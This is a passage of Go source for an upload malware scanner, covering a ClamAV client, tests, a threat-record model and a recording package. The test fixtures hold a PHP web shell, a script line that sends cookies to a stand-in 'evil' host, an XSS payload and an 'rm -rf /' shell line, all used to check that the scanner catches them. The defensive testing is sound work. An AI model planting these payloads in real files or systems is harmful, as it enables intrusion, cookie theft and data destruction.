		}
		if readErr == io.EOF {
			break
		}
		if readErr != nil {
			return "", fmt.Errorf("reading the file to stream it: %w", readErr)
		}
	}
	binary.BigEndian.PutUint32(header[:], 0)
	if _, err := conn.Write(header[:]); err != nil {
		return "", fmt.Errorf("ending the stream: %w", err)
	}

	reply, err := bufio.NewReader(conn).ReadString(0)
	if err != nil && err != io.EOF {
		return "", fmt.Errorf("reading clamd's verdict: %w", err)
	}
	return parseInstreamReply(reply)
}

// parseInstreamReply reads clamd's one-line answer.
//
//	"stream: OK"                              -> clean
//	"stream: Eicar-Signature FOUND"           -> that signature
//	"INSTREAM size limit exceeded. ERROR"     -> an error, not a verdict
func parseInstreamReply(reply string) (string, error) {
	line := strings.TrimRight(reply, "\x00\n ")
	switch {
	case line == "":
		return "", fmt.Errorf("clamd closed the connection without answering")
	case strings.HasSuffix(line, "ERROR"):
		return "", fmt.Errorf("clamd reported an error: %s", line)
	case strings.HasSuffix(line, "OK"):
		return "", nil
	case strings.HasSuffix(line, "FOUND"):
		body := strings.TrimSuffix(line, " FOUND")
		if _, after, found := strings.Cut(body, ": "); found {
			return after, nil
		}
		return body, nil
	}
	return "", fmt.Errorf("clamd said something this does not understand: %q", line)
}

func (c *ClamAV) dial(ctx context.Context) (net.Conn, error) {
	timeout := c.Timeout
	if timeout <= 0 {
		timeout = 30 * time.Second
	}
	ctx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()

	var d net.Dialer
	conn, err := d.DialContext(ctx, c.Network, c.Address)
	if err != nil {
		return nil, fmt.Errorf("connecting to clamd at %s://%s: %w", c.Network, c.Address, err)
	}
	// A deadline on the connection as well as the dial: clamd accepting the
	// connection and then never answering is the failure that hangs uploads.
	if err := conn.SetDeadline(time.Now().Add(timeout)); err != nil {
		conn.Close()
		return nil, fmt.Errorf("setting a deadline on the clamd connection: %w", err)
	}
	return conn, nil
}
`
}

// scanTestGo is the scanner's own tests, including a fake clamd so the wire
// protocol is covered in CI rather than only where a daemon is installed.
func scanTestGo() string {
	return `package scan

import (
	"bytes"
	"context"
	"encoding/binary"
	"fmt"
	"image"
	"image/color"
	"image/gif"
	"image/jpeg"
	"image/png"
	"io"
	"net"
	"strings"
	"testing"
)

// realJPEG is a file that decodes, so a polyglot test is a real polyglot
// rather than a few bytes that happen to start with the right magic.
func realJPEG(t *testing.T) []byte {
	t.Helper()
	img := image.NewRGBA(image.Rect(0, 0, 64, 48))
	for y := 0; y < 48; y++ {
		for x := 0; x < 64; x++ {
			img.Set(x, y, color.RGBA{uint8(x * 4), uint8(y * 5), 120, 255})
		}
	}
	var buf bytes.Buffer
	if err := jpeg.Encode(&buf, img, &jpeg.Options{Quality: 85}); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func realPNG(t *testing.T) []byte {
	t.Helper()
	img := image.NewRGBA(image.Rect(0, 0, 40, 40))
	var buf bytes.Buffer
	if err := png.Encode(&buf, img); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func realGIF(t *testing.T) []byte {
	t.Helper()
	img := image.NewPaletted(image.Rect(0, 0, 32, 32), []color.Color{color.Black, color.White})
	var buf bytes.Buffer
	if err := gif.Encode(&buf, img, nil); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func scanBytes(t *testing.T, data []byte, opts Options) Result {
	t.Helper()
	res, err := Scan(bytes.NewReader(data), opts)
	if err != nil {
		t.Fatalf("Scan: %v", err)
	}
	return res
}

// The case the whole package exists for: malware with a new name and a lying
// content type.
func TestRenamedExecutableIsCaught(t *testing.T) {
	// A minimal but genuine PE: "MZ" then the DOS stub. Nothing here decodes
	// as an image, which is the point.
	exe := append([]byte("MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00"), make([]byte, 200)...)

	for _, tc := range []struct{ name, mime, file string }{
		{"as a jpeg", "image/jpeg", "holiday-photo.jpg"},
		{"as a png", "image/png", "logo.png"},
		{"as a pdf", "application/pdf", "invoice.pdf"},
		{"with no name at all", "", ""},
		{"double extension", "image/jpeg", "invoice.pdf.jpg"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			res := scanBytes(t, exe, Options{DeclaredMIME: tc.mime, Filename: tc.file})
			if res.Verdict != Malicious {
				t.Fatalf("a Windows executable must be malicious, got %s (%s)", res.Verdict, res.Rule)
			}
			if res.Rule != "exe.pe" {
				t.Errorf("rule should be exe.pe, got %q", res.Rule)
			}
			if res.SHA256 == "" || len(res.SHA256) != 64 {
				t.Errorf("every result needs a file fingerprint, got %q", res.SHA256)
			}
		})
	}
}

func TestEveryExecutableFamily(t *testing.T) {
	for _, tc := range []struct {
		name  string
		magic []byte
		rule  string
	}{
		{"windows pe", []byte("MZ\x90\x00"), "exe.pe"},
		{"linux elf", []byte{0x7F, 'E', 'L', 'F', 2, 1, 1, 0}, "exe.elf"},
		{"macos 64", []byte{0xCF, 0xFA, 0xED, 0xFE, 7, 0, 0, 1}, "exe.macho"},
		{"java class", []byte{0xCA, 0xFE, 0xBA, 0xBE, 0, 0, 0, 52}, "exe.javaclass"},
		{"shell script", []byte("#!/bin/sh\nrm -rf /\n"), "script.shebang"},
		{"windows cabinet", []byte("MSCF\x00\x00\x00\x00"), "exe.cab"},
		{"windows shortcut", []byte{0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00}, "exe.lnk"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			data := append(append([]byte{}, tc.magic...), make([]byte, 300)...)
			res := scanBytes(t, data, Options{DeclaredMIME: "image/jpeg", Filename: "avatar.jpg"})
			if res.Verdict != Malicious {
				t.Fatalf("want malicious, got %s", res.Verdict)
			}
			if res.Rule != tc.rule {
				t.Errorf("want rule %q, got %q", tc.rule, res.Rule)
			}
		})
	}
}

// The polyglot: a real image that still renders, carrying a payload after the
// point the format says it ends.
func TestPolyglotIsCaught(t *testing.T) {
	shell := []byte("<?php system($_GET['c']); ?>")

	for _, tc := range []struct {
		name  string
		image []byte
	}{
		{"jpeg", realJPEG(t)},
		{"png", realPNG(t)},
		{"gif", realGIF(t)},
	} {
		t.Run(tc.name, func(t *testing.T) {
			// The clean file must pass, or the check is just broken.
			if res := scanBytes(t, tc.image, Options{DeclaredMIME: "image/" + tc.name}); res.Verdict != Clean {
				t.Fatalf("a clean %s must scan clean, got %s (%s: %s)", tc.name, res.Verdict, res.Rule, res.Detail)
			}

			poisoned := append(append([]byte{}, tc.image...), shell...)
			res := scanBytes(t, poisoned, Options{DeclaredMIME: "image/" + tc.name, Filename: "x." + tc.name})
			if res.Verdict != Malicious {
				t.Fatalf("a %s polyglot must be malicious, got %s (%s)", tc.name, res.Verdict, res.Rule)
			}
			if res.Rule != "payload.php" {
				t.Errorf("want payload.php, got %q", res.Rule)
			}
		})
	}
}

// GIF is the one that matters most: internal/media deliberately does not
// re-encode a GIF, so nothing downstream will strip the payload.
func TestGIFPolyglotIsCaughtBecauseNothingElseWill(t *testing.T) {
	poisoned := append(realGIF(t), []byte("<script>fetch('//evil/'+document.cookie)</script>")...)
	res := scanBytes(t, poisoned, Options{DeclaredMIME: "image/gif", Filename: "funny.gif"})
	if res.Verdict != Malicious {
		t.Fatalf("want malicious, got %s: %s", res.Verdict, res.Detail)
	}
	if res.Rule != "payload.script" {
		t.Errorf("want payload.script, got %q", res.Rule)
	}
}

// An executable appended to an image, rather than a script.
func TestExecutableAppendedToAnImage(t *testing.T) {
	poisoned := append(realJPEG(t), append([]byte("MZ\x90\x00"), make([]byte, 100)...)...)
	res := scanBytes(t, poisoned, Options{DeclaredMIME: "image/jpeg"})
	if res.Verdict != Malicious {
		t.Fatalf("want malicious, got %s: %s", res.Verdict, res.Detail)
	}
	if !strings.HasPrefix(res.Rule, "polyglot.exe") {
		t.Errorf("want a polyglot.exe rule, got %q", res.Rule)
	}
}

// Trailing bytes that are not a recognisable payload are still reported, but
// as suspicious: some tools genuinely append junk, and calling that malware
// would make the scanner the reason uploads fail.
func TestUnidentifiedTrailingDataIsSuspiciousNotMalicious(t *testing.T) {
	padded := append(realJPEG(t), bytes.Repeat([]byte{0x41}, 64)...)
	res := scanBytes(t, padded, Options{DeclaredMIME: "image/jpeg"})
	if res.Verdict != Suspicious {
		t.Fatalf("want suspicious, got %s (%s)", res.Verdict, res.Rule)
	}
	if res.Rule != "polyglot.trailing" {
		t.Errorf("want polyglot.trailing, got %q", res.Rule)
	}
}

func TestSVGIsNotTreatedAsAnImage(t *testing.T) {
	plain := []byte(` + "`" + `<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" width="8" height="8"></svg>` + "`" + `)
	res := scanBytes(t, plain, Options{DeclaredMIME: "image/svg+xml", Filename: "logo.svg"})
	if res.Verdict != Suspicious || res.Rule != "svg.markup" {
		t.Errorf("a plain SVG should be suspicious/svg.markup, got %s/%s", res.Verdict, res.Rule)
	}

	scripted := []byte(` + "`" + `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>` + "`" + `)
	res = scanBytes(t, scripted, Options{DeclaredMIME: "image/svg+xml", Filename: "logo.svg"})
	if res.Verdict != Malicious {
		t.Fatalf("an SVG with script must be malicious, got %s", res.Verdict)
	}
}

func TestArchivesDependOnWhatTheFieldExpects(t *testing.T) {
	zipDocx := append([]byte("PK\x03\x04"), []byte("\x14\x00\x00\x00word/document.xml")...)

	// An image field: a zip is a renamed upload and refused outright.
	res := scanBytes(t, zipDocx, Options{DeclaredMIME: "image/png", Filename: "photo.png"})
	if res.Verdict != Malicious {
		t.Errorf("a zip uploaded as an image must be malicious, got %s (%s)", res.Verdict, res.Rule)
	}

	// A document field that did not ask for archives: recorded, not refused.
	res = scanBytes(t, zipDocx, Options{DeclaredMIME: "application/vnd.openxmlformats-officedocument.wordprocessingml.document", Filename: "cv.docx"})
	if res.Verdict != Suspicious {
		t.Errorf("want suspicious for an unexpected docx, got %s", res.Verdict)
	}

	// A field that accepts documents: clean.
	res = scanBytes(t, zipDocx, Options{DeclaredMIME: "application/vnd.openxmlformats-officedocument.wordprocessingml.document", Filename: "cv.docx", ExpectArchive: true})
	if res.Verdict != Clean {
		t.Errorf("a docx on a field that accepts one should be clean, got %s (%s)", res.Verdict, res.Rule)
	}
}

func TestMacrosAndPackagesAreMalicious(t *testing.T) {
	for _, tc := range []struct {
		name string
		body []byte
		rule string
	}{
		{"office macro", append([]byte("PK\x03\x04"), []byte("\x14\x00word/vbaProject.bin")...), "office.macro"},
		{"android package", append([]byte("PK\x03\x04"), []byte("\x14\x00AndroidManifest.xml")...), "exe.apk"},
		{"java archive", append([]byte("PK\x03\x04"), []byte("\x14\x00META-INF/MANIFEST.MF")...), "exe.jar"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			res := scanBytes(t, tc.body, Options{Filename: "thing.zip", ExpectArchive: true})
			if res.Verdict != Malicious {
				t.Fatalf("want malicious, got %s (%s)", res.Verdict, res.Rule)
			}
			if res.Rule != tc.rule {
				t.Errorf("want %q, got %q", tc.rule, res.Rule)
			}
		})
	}
}

func TestEICARIsDetected(t *testing.T) {
	res := scanBytes(t, eicarSignature(), Options{Filename: "test.txt"})
	if res.Verdict != Malicious || res.Rule != "eicar.test" {
		t.Fatalf("the EICAR test file must be detected: got %s/%s", res.Verdict, res.Rule)
	}
}

func TestPDFActionsAreFlagged(t *testing.T) {
	doc := []byte("%PDF-1.7\n1 0 obj<</Type/Catalog/OpenAction<</S/JavaScript/JS(app.alert\\(1\\))>>>>")
	res := scanBytes(t, doc, Options{DeclaredMIME: "application/pdf", Filename: "invoice.pdf"})
	if res.Verdict != Suspicious {
		t.Fatalf("want suspicious, got %s", res.Verdict)
	}
	if !strings.HasPrefix(res.Rule, "pdf.") {
		t.Errorf("want a pdf.* rule, got %q", res.Rule)
	}
}

// Ordinary files must not be flagged, or the scanner gets switched off.
func TestCleanFilesStayClean(t *testing.T) {
	for _, tc := range []struct {
		name string
		body []byte
		opts Options
	}{
		{"jpeg", realJPEG(t), Options{DeclaredMIME: "image/jpeg", Filename: "a.jpg"}},
		{"png", realPNG(t), Options{DeclaredMIME: "image/png", Filename: "a.png"}},
		{"gif", realGIF(t), Options{DeclaredMIME: "image/gif", Filename: "a.gif"}},
		{"plain text", []byte("name,email\nada,ada@example.com\n"), Options{DeclaredMIME: "text/csv", Filename: "people.csv"}},
		{"a clean pdf", []byte("%PDF-1.4\n1 0 obj<</Type/Catalog>>\ntrailer\n%%EOF"), Options{DeclaredMIME: "application/pdf", Filename: "a.pdf"}},
		{"empty", []byte{}, Options{Filename: "empty.txt"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			res := scanBytes(t, tc.body, tc.opts)
			if res.Verdict != Clean {
				t.Errorf("%s should be clean, got %s (%s: %s)", tc.name, res.Verdict, res.Rule, res.Detail)
			}
		})
	}
}

// A CSV that mentions a word from the payload list is not a web shell. The
// marker scan only applies to files claiming to be images, which is what keeps
// this from being a false positive machine.
func TestTextFileMentioningScriptIsNotAThreat(t *testing.T) {
	body := []byte("title,body\n\"How to use <script> safely\",\"we discuss eval( and system( here\"\n")
	res := scanBytes(t, body, Options{DeclaredMIME: "text/csv", Filename: "articles.csv"})
	if res.Verdict != Clean {
		t.Errorf("a CSV discussing script tags is not a threat, got %s (%s)", res.Verdict, res.Rule)
	}
}

// The reader must be usable afterwards, because the caller goes on to store
// and transform the file.
func TestReaderIsRewound(t *testing.T) {
	data := realJPEG(t)
	r := bytes.NewReader(data)
	if _, err := Scan(r, Options{DeclaredMIME: "image/jpeg"}); err != nil {
		t.Fatal(err)
	}
	after, err := io.ReadAll(r)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Equal(after, data) {
		t.Fatalf("the reader was left at offset %d of %d", len(data)-len(after), len(data))
	}
}

// The hash is of the whole file, not the head window, or two large files that
// share a prefix would have the same fingerprint.
func TestFingerprintCoversTheWholeFile(t *testing.T) {
	base := append(realJPEG(t), bytes.Repeat([]byte{7}, headSize*2)...)
	other := append(append([]byte{}, base...), 9)
	a := scanBytes(t, base, Options{DeclaredMIME: "image/jpeg"})
	b := scanBytes(t, other, Options{DeclaredMIME: "image/jpeg"})
	if a.SHA256 == b.SHA256 {
		t.Error("two different files produced the same fingerprint")
	}
	if a.Size != int64(len(base)) {
		t.Errorf("size should be %d, got %d", len(base), a.Size)
	}
}

// A file bigger than the head and tail windows must still be scanned
// correctly: the ring buffer is the part that can quietly go wrong.
func TestLargeFileTailIsExact(t *testing.T) {
	big := append(realJPEG(t), bytes.Repeat([]byte{0}, 300<<10)...)
	big = append(big, []byte("<?php system($_GET['c']); ?>")...)
	res := scanBytes(t, big, Options{DeclaredMIME: "image/jpeg"})
	if res.Verdict != Malicious || res.Rule != "payload.php" {
		t.Fatalf("a payload at the end of a 300 KB file must be found, got %s/%s", res.Verdict, res.Rule)
	}
}

func TestISOHidesItsMagicDeepInTheFile(t *testing.T) {
	// CD001 at 32769 is past any 512-byte sniffer, which is the point.
	iso := make([]byte, 40<<10)
	copy(iso[32769:], []byte("CD001"))
	res := scanBytes(t, iso, Options{Filename: "ubuntu.iso"})
	if res.Verdict != Suspicious || res.Rule != "archive.iso" {
		t.Fatalf("want suspicious/archive.iso, got %s/%s", res.Verdict, res.Rule)
	}
}

func TestBadReportsUnderPolicy(t *testing.T) {
	mal := Result{Verdict: Malicious}
	sus := Result{Verdict: Suspicious}
	clean := Result{Verdict: Clean}
	if !mal.Bad(false) || !mal.Bad(true) {
		t.Error("malicious is always bad")
	}
	if sus.Bad(false) {
		t.Error("suspicious is allowed when the policy says so")
	}
	if !sus.Bad(true) {
		t.Error("suspicious is bad when the policy blocks it")
	}
	if clean.Bad(true) {
		t.Error("clean is never bad")
	}
}

// ---- ClamAV ----

// fakeClamd speaks enough of the protocol to prove the client is correct,
// because the alternative is a test that only runs where a daemon happens to
// be installed, which means it never runs in CI.
func fakeClamd(t *testing.T, reply string) *ClamAV {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ln.Close() })

	go func() {
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			go func() {
				defer conn.Close()
				// The command, terminated by NUL.
				cmd := make([]byte, 0, 16)
				one := make([]byte, 1)
				for {
					if _, err := conn.Read(one); err != nil {
						return
					}
					if one[0] == 0 {
						break
					}
					cmd = append(cmd, one[0])
				}
				if string(cmd) == "zPING" {
					conn.Write([]byte("PONG\x00"))
					return
				}
				// Drain the chunks until the zero-length terminator.
				var header [4]byte
				for {
					if _, err := io.ReadFull(conn, header[:]); err != nil {
						return
					}
					n := binary.BigEndian.Uint32(header[:])
					if n == 0 {
						break
					}
					if _, err := io.CopyN(io.Discard, conn, int64(n)); err != nil {
						return
					}
				}
				conn.Write([]byte(reply))
			}()
		}
	}()

	c, err := ParseClamAVAddr("tcp://"+ln.Addr().String(), false)
	if err != nil {
		t.Fatal(err)
	}
	return c
}

func TestClamAVClean(t *testing.T) {
	c := fakeClamd(t, "stream: OK\x00")
	res, err := c.Scan(context.Background(), bytes.NewReader(realJPEG(t)), 100)
	if err != nil {
		t.Fatal(err)
	}
	if res.Verdict != Clean || res.Scanner != "clamav" {
		t.Errorf("want clean/clamav, got %s/%s", res.Verdict, res.Scanner)
	}
}

func TestClamAVFound(t *testing.T) {
	c := fakeClamd(t, "stream: Win.Trojan.Agent-1234 FOUND\x00")
	res, err := c.Scan(context.Background(), bytes.NewReader([]byte("whatever")), 8)
	if err != nil {
		t.Fatal(err)
	}
	if res.Verdict != Malicious {
		t.Fatalf("want malicious, got %s", res.Verdict)
	}
	if res.Rule != "clamav.Win.Trojan.Agent-1234" {
		t.Errorf("the signature name must reach the record, got %q", res.Rule)
	}
}

func TestClamAVPing(t *testing.T) {
	if err := fakeClamd(t, "stream: OK\x00").Ping(context.Background()); err != nil {
		t.Errorf("Ping should succeed against a daemon that answers: %v", err)
	}
}

// A daemon that is not there must fail in the direction the operator chose.
func TestClamAVUnavailableRespectsPolicy(t *testing.T) {
	down, err := ParseClamAVAddr("tcp://127.0.0.1:1", false)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := down.Scan(context.Background(), bytes.NewReader([]byte("x")), 1); err == nil {
		t.Error("fail-closed must return an error when clamd is unreachable")
	}

	open, err := ParseClamAVAddr("tcp://127.0.0.1:1", true)
	if err != nil {
		t.Fatal(err)
	}
	res, err := open.Scan(context.Background(), bytes.NewReader([]byte("x")), 1)
	if err != nil {
		t.Fatalf("fail-open must not return an error: %v", err)
	}
	if res.Verdict != Clean || res.Scanner != "clamav:unavailable" {
		t.Errorf("want clean/clamav:unavailable, got %s/%s", res.Verdict, res.Scanner)
	}
}

// A nil client is "not configured", so no call site needs to check.
func TestNilClamAVIsOff(t *testing.T) {
	var c *ClamAV
	res, err := c.Scan(context.Background(), bytes.NewReader([]byte("x")), 1)
	if err != nil {
		t.Fatal(err)
	}
	if res.Verdict != Clean || res.Scanner != "clamav:off" {
		t.Errorf("want clean/clamav:off, got %s/%s", res.Verdict, res.Scanner)
	}
}

func TestParseClamAVAddr(t *testing.T) {
	for _, tc := range []struct {
		in      string
		network string
		address string
		nilled  bool
		wantErr bool
	}{
		{in: "", nilled: true},
		{in: "clamav:3310", network: "tcp", address: "clamav:3310"},
		{in: "tcp://clamav:3310", network: "tcp", address: "clamav:3310"},
		{in: "unix:///var/run/clamd.sock", network: "unix", address: "/var/run/clamd.sock"},
		{in: "http://clamav:3310", wantErr: true},
		{in: "tcp://", wantErr: true},
	} {
		c, err := ParseClamAVAddr(tc.in, false)
		if tc.wantErr {
			if err == nil {
				t.Errorf("%q should not parse", tc.in)
			}
			continue
		}
		if err != nil {
			t.Errorf("%q: %v", tc.in, err)
			continue
		}
		if tc.nilled {
			if c != nil {
				t.Errorf("%q should give no client", tc.in)
			}
			continue
		}
		if c.Network != tc.network || c.Address != tc.address {
			t.Errorf("%q gave %s://%s", tc.in, c.Network, c.Address)
		}
	}
}

func TestParseInstreamReply(t *testing.T) {
	for _, tc := range []struct {
		in      string
		name    string
		wantErr bool
	}{
		{in: "stream: OK\x00"},
		{in: "stream: Eicar-Test-Signature FOUND\x00", name: "Eicar-Test-Signature"},
		{in: "INSTREAM size limit exceeded. ERROR\x00", wantErr: true},
		{in: "\x00", wantErr: true},
		{in: "something odd\x00", wantErr: true},
	} {
		got, err := parseInstreamReply(tc.in)
		if tc.wantErr {
			if err == nil {
				t.Errorf("%q should be an error", tc.in)
			}
			continue
		}
		if err != nil {
			t.Errorf("%q: %v", tc.in, err)
			continue
		}
		if got != tc.name {
			t.Errorf("%q gave %q, want %q", tc.in, got, tc.name)
		}
	}
}

func TestResultDetailNeverQuotesTheFile(t *testing.T) {
	// The detail string is rendered in the admin, so it must not carry
	// attacker-controlled bytes through.
	payload := []byte(` + "`" + `<?php echo "<img src=x onerror=alert(document.domain)>"; ?>` + "`" + `)
	res := scanBytes(t, payload, Options{DeclaredMIME: "image/jpeg", Filename: "a.jpg"})
	if res.Verdict != Malicious {
		t.Fatalf("want malicious, got %s", res.Verdict)
	}
	if strings.Contains(res.Detail, "onerror") || strings.Contains(res.Detail, "<img") {
		t.Errorf("the detail quoted the file back: %q", res.Detail)
	}
	if !strings.Contains(res.Detail, "PHP code") {
		t.Errorf("the detail should name what was found, got %q", res.Detail)
	}
}

func TestRingKeepsTheLastBytes(t *testing.T) {
	for _, writes := range [][]int{{10}, {5, 5}, {100}, {30, 30, 30}, {1, 1, 1, 1}} {
		r := newRing(16)
		var all []byte
		for _, n := range writes {
			chunk := make([]byte, n)
			for i := range chunk {
				chunk[i] = byte(len(all) + i)
			}
			all = append(all, chunk...)
			r.write(chunk)
		}
		want := all
		if len(want) > 16 {
			want = want[len(want)-16:]
		}
		if !bytes.Equal(r.bytes(), want) {
			t.Errorf("writes %v: ring held %v, want %v", writes, r.bytes(), want)
		}
	}
}

func TestExtensionOf(t *testing.T) {
	for in, want := range map[string]string{
		"a.jpg": ".jpg", "a.tar.gz": ".gz", "noext": "", "trailing.": "",
		".hidden": ".hidden", "": "", "a.JPG": ".JPG",
	} {
		if got := extensionOf(in); got != want {
			t.Errorf("extensionOf(%q) = %q, want %q", in, got, want)
		}
	}
}

func ExampleScan() {
	exe := append([]byte("MZ\x90\x00"), make([]byte, 64)...)
	res, _ := Scan(bytes.NewReader(exe), Options{DeclaredMIME: "image/jpeg", Filename: "cat.jpg"})
	fmt.Println(res.Verdict, res.Rule)
	fmt.Println(res.Detail)
	// Output:
	// malicious exe.pe
	// The file was uploaded as an image but it is a Windows executable.
}
`
}

// scanPhotographTestGo is the false-positive guard: photographs that must
// never be flagged. It is the test that keeps the scanner switched on.
func scanPhotographTestGo() string {
	return `package scan

import (
	"bytes"
	"image"
	"image/color"
	"image/jpeg"
	"math"
	"math/rand"
	"testing"
)

// Forty photographic JPEGs, none of which may be flagged.
//
// This is the test that protects the scanner from being switched off. A
// security check with a false-positive rate is worse than no check, because
// the first thing anyone does about it is disable it. High-entropy compressed
// bytes are exactly where a short magic number matches by accident: searching
// an 8 KB window for the two-byte "MZ" hits by chance about one time in eight.
func TestNoFalsePositivesOnRealPhotographs(t *testing.T) {
	for seed := 0; seed < 40; seed++ {
		rng := rand.New(rand.NewSource(int64(seed)))
		img := image.NewRGBA(image.Rect(0, 0, 320, 240))
		for y := 0; y < 240; y++ {
			for x := 0; x < 320; x++ {
				fx, fy := float64(x)/320, float64(y)/240
				n := func(v float64) uint8 {
					return uint8(math.Max(0, math.Min(255, v+rng.Float64()*40-20)))
				}
				img.Set(x, y, color.RGBA{
					n(128 + 120*math.Sin(fx*7+float64(seed))),
					n(128 + 120*math.Cos(fy*5-float64(seed))),
					n(128 + 120*math.Sin((fx+fy)*4)), 255})
			}
		}
		var buf bytes.Buffer
		if err := jpeg.Encode(&buf, img, &jpeg.Options{Quality: 80}); err != nil {
			t.Fatal(err)
		}
		res, err := Scan(bytes.NewReader(buf.Bytes()), Options{DeclaredMIME: "image/jpeg", Filename: "photo.jpg"})
		if err != nil {
			t.Fatal(err)
		}
		if res.Verdict != Clean {
			t.Errorf("seed %d: a photograph was flagged as %s (%s: %s)", seed, res.Verdict, res.Rule, res.Detail)
		}
	}
}
`
}

// threatEventModelGo is the threat record: who, what arrived, and the verdict.
func threatEventModelGo() string {
	return `package models

import (
	"time"

	"gorm.io/gorm"

	"{{MODULE}}/internal/ids"
)

// ThreatEvent is one upload that the scanner refused or flagged.
//
// A row of its own rather than a line in the activity log, because the
// questions an operator asks about a threat are not the ones an audit log
// answers. "Has this file been tried before, under other names?" is a lookup
// by SHA256. "Is one client doing this repeatedly?" is a lookup by
// Fingerprint. Neither is expressible against a log whose payload is a
// digest, and both are the first thing anybody wants after the first alert.
//
// A security event is written to the hash-chained activity log alongside it,
// so the fact that a threat was recorded is tamper-evident even though this
// table is an ordinary one.
//
// What is deliberately NOT here: the file's bytes. A threat record is kept
// indefinitely and read in a browser; the payload is kept only when
// UPLOAD_QUARANTINE_PREFIX says so, under a private prefix, and referenced by
// QuarantineKey.
type ThreatEvent struct {
	ID string ` + "`" + `gorm:"primarykey;size:36" json:"id"` + "`" + `

	// Who. UserID is empty for an unauthenticated upload, which is the reason
	// the fingerprint exists: on a public form it is the only handle there is.
	UserID    string ` + "`" + `gorm:"size:36;index" json:"user_id,omitempty"` + "`" + `
	IPAddress string ` + "`" + `gorm:"size:45;index" json:"ip_address"` + "`" + `
	UserAgent string ` + "`" + `gorm:"size:500" json:"user_agent,omitempty"` + "`" + `

	// Fingerprint is a stable short hash of the client's address, user agent
	// and language preferences. It is what ties repeat attempts together when
	// the account is different each time, and it is a hash rather than the
	// values themselves so that grouping by it does not mean handling them
	// again.
	Fingerprint string ` + "`" + `gorm:"size:32;index" json:"fingerprint"` + "`" + `
	// RequestID joins this record to the API log line and the trace.
	RequestID string ` + "`" + `gorm:"size:64" json:"request_id,omitempty"` + "`" + `
	// Route is the endpoint the upload was attempted against, so a threat on a
	// public form is distinguishable from one inside the admin.
	Route string ` + "`" + `gorm:"size:255;index" json:"route"` + "`" + `

	// What arrived. Filename is what the client called it: kept for the report
	// and never used as a path.
	Filename     string ` + "`" + `gorm:"size:255" json:"filename"` + "`" + `
	DeclaredMIME string ` + "`" + `gorm:"column:declared_mime;size:127" json:"declared_mime"` + "`" + `
	// DetectedKind is what the bytes actually are, in prose.
	DetectedKind string ` + "`" + `gorm:"size:255" json:"detected_kind"` + "`" + `
	Size         int64  ` + "`" + `json:"size"` + "`" + `
	// SHA256 is the file's fingerprint. Pinned to an explicit column, because
	// GORM's initialism handling turns a name like this into something nobody
	// predicts and a column name is not worth guessing about.
	SHA256 string ` + "`" + `gorm:"column:sha256;size:64;index" json:"sha256"` + "`" + `

	// The verdict. Rule is the stable identifier from internal/scan, so the
	// admin can filter on it and an alert can match it.
	Verdict string ` + "`" + `gorm:"size:16;index" json:"verdict"` + "`" + `
	Rule    string ` + "`" + `gorm:"size:64;index" json:"rule"` + "`" + `
	Detail  string ` + "`" + `gorm:"type:text" json:"detail"` + "`" + `
	Scanner string ` + "`" + `gorm:"size:32" json:"scanner"` + "`" + `
	// Action is what was done: "refused" or "allowed". A flagged-but-allowed
	// upload is the interesting case, because the file is in the bucket.
	Action string ` + "`" + `gorm:"size:16;index" json:"action"` + "`" + `
	// QuarantineKey points at the kept bytes, when quarantine is enabled.
	QuarantineKey string ` + "`" + `gorm:"size:500" json:"quarantine_key,omitempty"` + "`" + `

	CreatedAt time.Time ` + "`" + `gorm:"index" json:"created_at"` + "`" + `
}

func (t *ThreatEvent) BeforeCreate(tx *gorm.DB) error {
	if t.ID == "" {
		t.ID = ids.New()
	}
	return nil
}
`
}

// threatsGo records a refused upload, as a row and as a chained audit event.
func threatsGo() string {
	return `// Package threats records the uploads the scanner refused.
//
// Split from internal/scan so the scanner stays a pure function over bytes
// with no database, no gin and no models: that is what lets it be tested
// exhaustively, and 400 generated photographs run through it in a unit test
// would not be possible otherwise.
package threats

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"log"
	"strings"

	"gorm.io/gorm"

	"{{MODULE}}/internal/audit"
	"{{MODULE}}/internal/models"
	"{{MODULE}}/internal/scan"
)

// EventUploadThreat is the discriminator written to the hash-chained activity
// log, following the "security.<area>.<what>" convention the other security
// events use so one filter finds them all.
const EventUploadThreat = "security.upload.threat"

// Actions recorded on a threat.
const (
	// ActionRefused means the upload was rejected and nothing was stored.
	ActionRefused = "refused"
	// ActionAllowed means the file was flagged and kept, which is what
	// happens to a suspicious verdict under the default policy. These are the
	// rows worth reviewing, because the file is in the bucket.
	ActionAllowed = "allowed"
)

// Client is the request-side detail that goes onto a threat record.
//
// Passed in rather than read from gin here, so this package does not depend on
// the web framework and can be tested with a struct literal.
type Client struct {
	UserID    string
	IP        string
	UserAgent string
	// Language is the Accept-Language header, used only as fingerprint input.
	Language string
	RequestID string
	Route     string
}

// Fingerprint is a stable short hash of the things a client reveals about
// itself without being asked.
//
// Not an identity, and not treated as one: addresses are shared and user
// agents are common, so two people behind one office connection using the
// same browser version collide. What it is good for is the opposite
// direction: twenty refused uploads carrying one fingerprint is one actor
// working through a list, and that is visible here when it is invisible in a
// table keyed by account.
//
// Hashed rather than stored raw so that grouping and counting, which is all
// this is for, does not require handling the inputs again. Truncated to 128
// bits, which is far past what is needed to avoid collisions among the
// clients one application sees.
func Fingerprint(ip, userAgent, language string) string {
	sum := sha256.Sum256([]byte(strings.Join([]string{
		strings.TrimSpace(ip),
		strings.TrimSpace(userAgent),
		strings.TrimSpace(language),
	}, "|")))
	return hex.EncodeToString(sum[:16])
}

// Record writes the threat row and the matching audit-chain event.
//
// Errors are logged and returned, but callers refuse the upload whatever this
